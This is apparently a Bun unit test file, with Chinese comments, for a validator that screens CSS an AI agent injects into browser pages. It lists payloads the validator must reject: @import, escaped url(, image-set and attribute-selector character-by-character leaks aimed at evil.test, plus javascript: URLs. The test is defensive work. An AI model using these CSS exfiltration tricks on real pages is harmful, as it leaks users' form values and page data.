/**
 * browser_inject_css 的注入校验：只挡「能把页面数据送出去」的写法。
 */
import { describe, expect, test } from "bun:test";
import { AGENT_CSS_MAX_CHARS, agentCssRejection } from "../main/browser-css";

describe("agentCssRejection", () => {
  test("普通样式放行", () => {
    expect(agentCssRejection("body{background:#111;color:#eee}")).toBeNull();
    expect(agentCssRejection(".ad{display:none}")).toBeNull();
    expect(agentCssRejection(":root{--gap:8px}")).toBeNull();
    expect(agentCssRejection("img{filter:grayscale(1);transform:scale(1.02)}")).toBeNull();
  });

  test("data: 与 #片段引用放行（本地资源，不会发请求）", () => {
    expect(agentCssRejection(`.a{background:url("data:image/svg+xml;base64,AAA")}`)).toBeNull();
    expect(agentCssRejection(".b{fill:url(#grad)}")).toBeNull();
  });

  test("@import 一律拒绝（远程样式表绕开面板网络审计）", () => {
    expect(agentCssRejection(`@import url("https://evil.test/x.css");`)).toBeTruthy();
    expect(agentCssRejection("@IMPORT 'https://evil.test/x.css';")).toBeTruthy();
  });

  test("反斜杠转义一律拒绝：\\75 rl( 解析后就是 url(", () => {
    // 字面正则看不见转义写法，但 CSS 解析器会先解码——这是绕过 url()/@import 检查的路径
    expect(agentCssRejection(".x{background:\\75 rl(https://evil.test/x)}")).toBeTruthy();
    expect(agentCssRejection("@\\69 mport 'https://evil.test/x.css';")).toBeTruthy();
    expect(agentCssRejection(".x{content:'\\2014'}")).toBeTruthy();
  });

  test("image-set 的裸字符串参数拒绝（它根本不经过 url()）", () => {
    expect(
      agentCssRejection('.x{background-image:image-set("https://evil.test/l" 1x)}'),
    ).toBeTruthy();
    expect(
      agentCssRejection('.x{background-image:-webkit-image-set("https://evil.test/l" 1x)}'),
    ).toBeTruthy();
  });

  test("非 data: 的 url() 拒绝：堵掉 CSS 属性选择器逐字符外带", () => {
    expect(
      agentCssRejection("input[value^='a']{background:url(https://evil.test/leak?a)}"),
    ).toBeTruthy();
    expect(agentCssRejection(".x{background:url(//evil.test/p.png)}")).toBeTruthy();
    expect(agentCssRejection(".x{background:url(/local-path.png)}")).toBeTruthy();
  });

  test("javascript: 伪协议拒绝", () => {
    expect(agentCssRejection(".x{background:url(javascript:alert(1))}")).toBeTruthy();
  });

  test("超长样式拒绝", () => {
    expect(agentCssRejection("a".repeat(AGENT_CSS_MAX_CHARS + 1))).toBeTruthy();
    expect(agentCssRejection("a".repeat(AGENT_CSS_MAX_CHARS))).toBeNull();
  });
});
